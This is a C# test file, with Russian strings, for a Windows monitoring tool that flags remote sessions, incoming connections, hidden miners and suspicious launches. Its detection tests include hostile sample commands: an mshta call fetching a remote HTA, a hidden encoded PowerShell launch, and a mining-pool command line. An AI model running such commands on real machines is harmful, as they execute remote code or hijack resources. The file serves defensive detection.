using System;
using System.Collections.Generic;
using System.IO;
using System.Linq;
using PcCheck.Checks;
using PcCheck.Model;
using PcCheck.Watch;
using Xunit;

namespace PcCheck.Tests
{
    /// <summary>Журнал наблюдения: как показания складываются в события и что о них говорит отчёт.</summary>
    public sealed partial class WatchRuleTests : IDisposable
    {
        private const string Chrome = @"C:\Program Files\Google\Chrome\Application\chrome.exe";
        private const string Hidden = @"C:\Users\Мария\AppData\Local\Temp\host.exe";

        private readonly string _folder = Path.Combine(Path.GetTempPath(), "PcCheck.Tests " + Guid.NewGuid());
        private readonly Dictionary<string, FileFacts> _files = new Dictionary<string, FileFacts> { [Hidden] = Sample.Unsigned() };
        private readonly Dictionary<int, string> _commands = new Dictionary<int, string>();
        private readonly List<Episode> _told = new List<Episode>();
        private readonly List<WatchDay> _finished = new List<WatchDay>();
        private readonly WatchRecorder _recorder;
        private DateTime _now = new DateTime(2026, 12, 21, 20, 0, 0);

        public WatchRuleTests()
        {
            _recorder = new WatchRecorder(date => new WatchDay { Date = date }, path => _files.TryGetValue(path, out FileFacts file) ? file : Sample.Signed("Someone"), id => _commands.TryGetValue(id, out string command) ? command : null);
            _recorder.Noticed += _told.Add;
            _recorder.DayFinished += _finished.Add;
        }

        public void Dispose()
        {
            if (Directory.Exists(_folder)) Directory.Delete(_folder, true);
        }

        /// <summary>Один замер через десять секунд после прошлого.</summary>
        private void See(TimeSpan idle, Action<WatchSample> fill = null, params string[] programs)
        {
            _now = _now.AddSeconds(10);
            var sample = new WatchSample { When = _now, Idle = idle, Cpu = new Dictionary<int, double>(), Gpu = new Dictionary<int, double>() };
            for (int i = 0; i < programs.Length; i++) sample.Programs[100 + i] = programs[i];
            fill?.Invoke(sample);
            _recorder.Accept(sample);
        }

        private static readonly TimeSpan Here = TimeSpan.FromSeconds(1), Away = TimeSpan.FromMinutes(5);

        private static Action<WatchSample> Started(int id = 100) => s => s.Fresh.Add(id);

        private static Action<WatchSample> Busy(double cpu, double gpu = 0) => s =>
        {
            s.Cpu[100] = cpu;
            s.Gpu[100] = gpu;
        };

        private static Action<WatchSample> Connected(int port, string from, bool listening = true) => s =>
        {
            if (listening) s.Connections.Add(new ConnectionFact { ProcessId = 100, Listening = true, LocalAddress = "0.0.0.0", LocalPort = port });
            s.Connections.Add(new ConnectionFact { ProcessId = 100, LocalAddress = "192.168.1.5", LocalPort = port, RemoteAddress = from, RemotePort = 50000 });
        };

        [Fact]
        public void Program_is_written_down_with_its_starts_and_times()
        {
            See(Here, Started(), Chrome);
            Assert.Equal(0, _recorder.Day.Programs.Single().Starts);
            See(Here);
            See(Here, Started(), Chrome, Hidden);
            WatchedProgram chrome = _recorder.Day.Programs.Single(p => p.Path == Chrome);
            Assert.Equal(1, chrome.Starts);
            Assert.Equal(TimeSpan.FromSeconds(20), chrome.Last - chrome.First);
            Assert.True(_recorder.Day.Programs.Single(p => p.Path == Hidden).Unsigned);
            Assert.Equal(TimeSpan.FromSeconds(20), _recorder.Day.Watched);
        }

        [Fact]
        public void File_replaced_between_starts_is_looked_at_again()
        {
            See(Here, null, Chrome);
            _files[Chrome] = Sample.Unsigned();
            See(Here, null, Chrome);
            Assert.False(_recorder.Day.Programs.Single().Unsigned);
            See(Here, Started(), Chrome);
            Assert.True(_recorder.Day.Programs.Single().Unsigned);
        }

        [Fact]
        public void Remote_session_is_one_event_until_it_ends_for_long()
        {
            Action<WatchSample> remote = s => s.Sessions.Add(new SessionFact { Id = 2, User = "Мария", Active = true, Remote = true, ClientName = "PC-7", ClientAddress = "203.0.113.9" });
            for (int i = 0; i < 12; i++) See(Here, remote);
            Episode session = Assert.Single(_recorder.Day.Episodes);
            Assert.Equal(TimeSpan.FromSeconds(110), session.To - session.From);
            Assert.Same(session, Assert.Single(_told));
            Assert.Equal(Level.Warning, WatchChecks.Judge(session).Level);

            _now = _now.AddMinutes(15);
            See(Here, remote);
            Assert.Equal(2, _recorder.Day.Episodes.Count);
        }

        [Fact]
        public void Own_session_at_the_desk_is_not_an_event()
        {
            See(Here, s => s.Sessions.Add(new SessionFact { Id = 1, User = "Мария", Active = true }));
            Assert.Empty(_recorder.Day.Episodes);
        }

        [Fact]
        public void Miner_that_hides_from_the_owner_is_caught()
        {
            for (int i = 0; i < 10; i++) See(Away, Busy(70), Hidden);
            for (int i = 0; i < 4; i++) See(Here, Busy(1), Hidden);
            Episode load = Assert.Single(_recorder.Day.Episodes);
            Assert.True(load.StoppedOnReturn);
            Assert.Equal(70, load.Cpu, 1);
            Finding finding = WatchChecks.Judge(load);
            Assert.Equal(Level.Danger, finding.Level);
            Assert.Contains("затихла, когда вы вернулись", finding.Title);
            Assert.Contains(load, _told);
        }

        [Fact]
        public void Honest_work_goes_on_when_the_owner_returns()
        {
            for (int i = 0; i < 10; i++) See(Away, Busy(10, 80), Chrome);
            for (int i = 0; i < 4; i++) See(Here, Busy(10, 80), Chrome);
            Episode load = Assert.Single(_recorder.Day.Episodes);
            Assert.False(load.StoppedOnReturn);
            Assert.Equal(Level.Info, WatchChecks.Judge(load).Level);
        }

        [Fact]
        public void Load_in_front_of_the_owner_and_a_short_burst_are_not_events()
        {
            for (int i = 0; i < 20; i++) See(Here, Busy(90), Hidden);
            for (int i = 0; i < 3; i++) See(Away, Busy(90), Hidden);
            for (int i = 0; i < 10; i++) See(Away, Busy(2), Hidden);
            Assert.Empty(_recorder.Day.Episodes);
        }

        [Theory]
        [InlineData(3389, "192.168.1.7", Level.Warning)]
        [InlineData(5900, "8.8.4.4", Level.Warning)]
        [InlineData(27015, "8.8.4.4", Level.Info)]
        public void Incoming_connection_is_judged_by_its_port(int port, string from, Level expected)
        {
            See(Here, Connected(port, from), Chrome);
            See(Here, Connected(port, from), Chrome);
            Episode episode = Assert.Single(_recorder.Day.Episodes);
            Finding finding = WatchChecks.Judge(episode);
            Assert.Equal(expected, finding.Level);
            Assert.Contains(finding.Details, d => d.Contains(port.ToString()) && d.Contains(from));
        }

        [Fact]
        public void Internet_is_told_about_even_after_a_connection_from_home()
        {
            for (int i = 1; i <= 7; i++) See(Here, Connected(5900, "192.168.1." + (10 + i)), Chrome);
            Assert.Contains("из вашей сети", WatchChecks.Judge(Assert.Single(_told)).Title);
            See(Here, Connected(5900, "8.8.4.4"), Chrome);
            Finding outside = WatchChecks.Judge(_told.Last());
            Assert.Equal(2, _told.Count);
            Assert.Contains("из интернета", outside.Title);
            Assert.Contains(outside.Details, d => d.Contains("8.8.4.4"));
        }

        [Theory]
        [InlineData("2a00:1370:8190:1111::7", "из вашей сети")]
        [InlineData("2a00:1370:8190:2222::7", "из интернета")]
        public void Neighbour_with_an_internet_looking_address_stays_at_home(string from, string title)
        {
            See(Here, s =>
            {
                s.Connections.Add(new ConnectionFact { ProcessId = 100, Listening = true, LocalAddress = "::", LocalPort = 5900 });
                s.Connections.Add(new ConnectionFact { ProcessId = 100, LocalAddress = "2a00:1370:8190:1111::5", LocalPort = 5900, RemoteAddress = from, RemotePort = 50000 });
            }, Chrome);
            WatchStore.Save(_recorder.Day, _folder);
            Episode kept = Assert.Single(WatchStore.LoadDay(_folder, _now).Episodes);
            foreach (Episode episode in _told.Concat(new[] { kept })) Assert.Contains(title, WatchChecks.Judge(episode).Title);
        }

        [Fact]
        public void Television_at_home_own_and_outgoing_connections_are_not_events()
        {
            See(Here, Connected(8060, "192.168.1.7"), Chrome);
            See(Here, Connected(3389, "127.0.0.1"), Chrome);
            See(Here, Connected(3389, "192.168.1.5"), Chrome);
            See(Away, Connected(50100, "8.8.4.4", false), Chrome);
            Assert.Empty(_recorder.Day.Episodes);
            WatchedProgram chrome = _recorder.Day.Programs.Single();
            Assert.Equal("8.8.4.4", chrome.Addresses.Single());
            Assert.True(chrome.OnlineAway);
        }

        [Fact]
        public void Remote_tool_running_before_is_written_but_a_fresh_one_is_told()
        {
            const string tool = @"C:\Program Files (x86)\AnyDesk\AnyDesk.exe";
            See(Here, null, tool);
            Assert.Equal(EpisodeKind.RemoteTool, _recorder.Day.Episodes.Single().Kind);
            Assert.Empty(_told);
            _now = _now.AddMinutes(20);
            See(Here, Started(), tool);
            Assert.Single(_told);
        }

        [Theory]
        [InlineData("mshta https://a.example/x.hta", Level.Danger)]
        [InlineData("-enc RwBlAHQALQBDAGgAaQBsAGQASQB0AGUAbQAgAEMAOgAvAFcAaQBuAGQAbwB3AHMA", Level.Ok)]
        [InlineData("-w hidden -enc RwBlAHQALQBDAGgAaQBsAGQASQB0AGUAbQAgAEMAOgAvAFcAaQBuAGQAbwB3AHMA", Level.Warning)]
        [InlineData("-NoLogo", Level.Ok)]
        public void Command_is_judged_when_the_program_starts(string command, Level expected)
        {
            const string shell = @"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe";
            _commands[100] = command;
            See(Here);
            See(Here, Started(), shell);
            See(Here, null, shell);
            Assert.Equal(expected == Level.Ok ? new Level[0] : new[] { expected }, _recorder.Day.Episodes.Select(e => WatchChecks.Judge(e).Level));
        }

        [Fact]
        public void Miner_is_recognised_by_its_command()
        {
            _commands[100] = "host.exe -o stratum+tcp://pool.example:3333";
            See(Here);
            See(Here, Started(), Hidden);
            Assert.Equal(Level.Danger, WatchChecks.Judge(_told.Single(e => e.Kind == EpisodeKind.Miner)).Level);
        }

        [Fact]
        public void Midnight_starts_a_new_day_and_sleep_is_not_counted()
        {
            _now = new DateTime(2026, 12, 21, 23, 59, 45);
            See(Here, null, Chrome);
            See(Here, null, Chrome);
            Assert.Equal(new DateTime(2026, 12, 22), _recorder.Day.Date);
            Assert.Equal(new DateTime(2026, 12, 21), Assert.Single(_finished).Date);
            Assert.Single(_recorder.Day.Programs);
            _now = _now.AddHours(7);
            See(Here, null, Chrome);
            Assert.Equal(TimeSpan.FromSeconds(10), _recorder.Day.Watched);
        }

        [Fact]
        public void Gaps_stay_in_the_journal()
        {
            for (int i = 0; i < 40; i++) See(Here, s => s.Gpu = null);
            Assert.Contains("видеокарт", _recorder.Day.Problems.Single());
            _recorder.Complain(_now, "Windows не отвечала");
            _recorder.Complain(_now, "Windows не отвечала");
            Assert.Equal(new[] { "Windows не отдаёт загрузку видеокарты", "Windows не отвечала" }, _recorder.Day.Problems);
        }

        private WatchDay Eventful()
        {
            for (int i = 0; i < 10; i++) See(Away, s => { Busy(70, 12.5)(s); Connected(3389, "8.8.4.4")(s); }, Hidden);
            for (int i = 0; i < 4; i++) See(Here, Busy(1), Hidden);
            _recorder.Complain(_now, "часть времени\tWindows не отвечала");
            return _recorder.Day;
        }

        [Fact]
        public void Day_survives_the_file()
        {
            WatchDay day = Eventful();
            WatchStore.Save(day, _folder);
            WatchDay loaded = WatchStore.LoadDay(_folder, day.Date);
            Assert.Equal(day.Watched, loaded.Watched);
            Assert.Equal(day.Problems, loaded.Problems);
            Assert.NotNull(loaded.SavedAt);
            Assert.Equal(day.Episodes.Select(Text), loaded.Episodes.Select(Text));
            Assert.Equal(day.Programs.Select(Text), loaded.Programs.Select(Text));
            Assert.NotEmpty(loaded.Episodes);
        }

        private static string Text(Episode e) => string.Join("|", e.Kind, e.Subject, e.Detail, e.From, e.To, e.Unsigned, e.ByMicrosoft, e.Cpu.ToString("0.#"), e.Gpu.ToString("0.#"), e.StoppedOnReturn, e.Severe, e.Unverified);

        private static string Text(WatchedProgram p) => string.Join("|", p.Path, p.First, p.Last, p.Starts, p.Unsigned, p.OnlineAway, p.Unverified, p.HiddenCommand, string.Join(" ", p.Addresses));

        [Fact]
        public void Only_old_days_are_forgotten()
        {
            foreach (int age in new[] { 0, 13, 14, 40 }) WatchStore.Save(new WatchDay { Date = _now.Date.AddDays(-age) }, _folder);
            string stranger = Path.Combine(_folder, "watch for birds.txt");
            File.WriteAllText(stranger, "не наше");
            WatchStore.Forget(_folder, _now);
            Assert.Equal(new[] { _now.Date.AddDays(-13), _now.Date }, WatchStore.Load(_folder, DateTime.MinValue).Select(d => d.Date));
            Assert.True(File.Exists(stranger));
        }

        [Fact]
        public void Spoiled_day_is_a_gap()
        {
            WatchStore.Save(new WatchDay { Date = Sample.Now.Date }, _folder);
            File.WriteAllText(Directory.GetFiles(_folder).Single(), "мусор");
            Snapshot s = Sample.CleanPc();
            s.Watch.Days = WatchStore.Load(_folder, Sample.Now.AddDays(-5));
            Assert.Equal(Level.Skipped, s.Check("watch").Level);
            Assert.Contains("испорчен", s.Check("watch").Gap);
        }

        [Fact]
        public void Report_tells_what_was_seen_and_whether_watching_is_on()
        {
            Snapshot s = Sample.CleanPc();
            Assert.Equal(Level.Ok, s.Check("watch").Level);
            Assert.Contains("6 ч", s.Check("watch").Summary);

            s.Watch.Days[0].Watched = TimeSpan.FromMinutes(5);
            Assert.Equal(Level.Skipped, s.Check("watch").Level);
            Assert.Contains("всего 5 мин", s.Check("watch").Gap);

            s.Watch.Days.Clear();
            Assert.Equal(Level.Skipped, s.Check("watch").Level);
            s.Watch.Running = false;
            Assert.Equal("Наблюдение выключено", s.Check("watch").Findings.Single().Title);

            s.Watch.Days.Add(Eventful());
            CheckResult result = s.Check("watch");
            Assert.Equal(Level.Danger, result.Level);
            Assert.Contains(result.Findings, f => f.Title.Contains("удалённый рабочий стол"));
            Assert.Contains(result.Findings, f => f.Details.Any(d => d.Contains(Hidden) && d.Contains("8.8.4.4")));
        }

        [Fact]
        public void Ordinary_events_are_gathered_into_one_line()
        {
            Snapshot s = Sample.CleanPc();
            for (int i = 0; i < 3; i++)
                s.Watch.Days[0].Episodes.Add(new Episode { Kind = EpisodeKind.Load, Subject = Chrome, Detail = "", From = Sample.Now.AddHours(-i), To = Sample.Now.AddHours(-i), Cpu = 40 });
            Finding finding = Assert.Single(s.Check("watch").Findings);
            Assert.Equal(Level.Info, finding.Level);
            Assert.Contains("всего раз: 3", finding.Details.Single());
        }

        [Fact]
        public void Journal_reads_as_plain_text()
        {
            string text = string.Join("\n", WatchText.Build(new[] { Eventful() }));
            Assert.Contains("21.12.2026", text);
            Assert.Contains("Опасно: host.exe нагружала компьютер без вас и затихла, когда вы вернулись", text);
            Assert.Contains("Пробел: часть времени", text);
            Assert.Contains(Hidden + ", без подписи: 8.8.4.4", text);
            Assert.Contains("Записей пока нет", string.Join("\n", WatchText.Build(new WatchDay[0])));
        }
    }
}
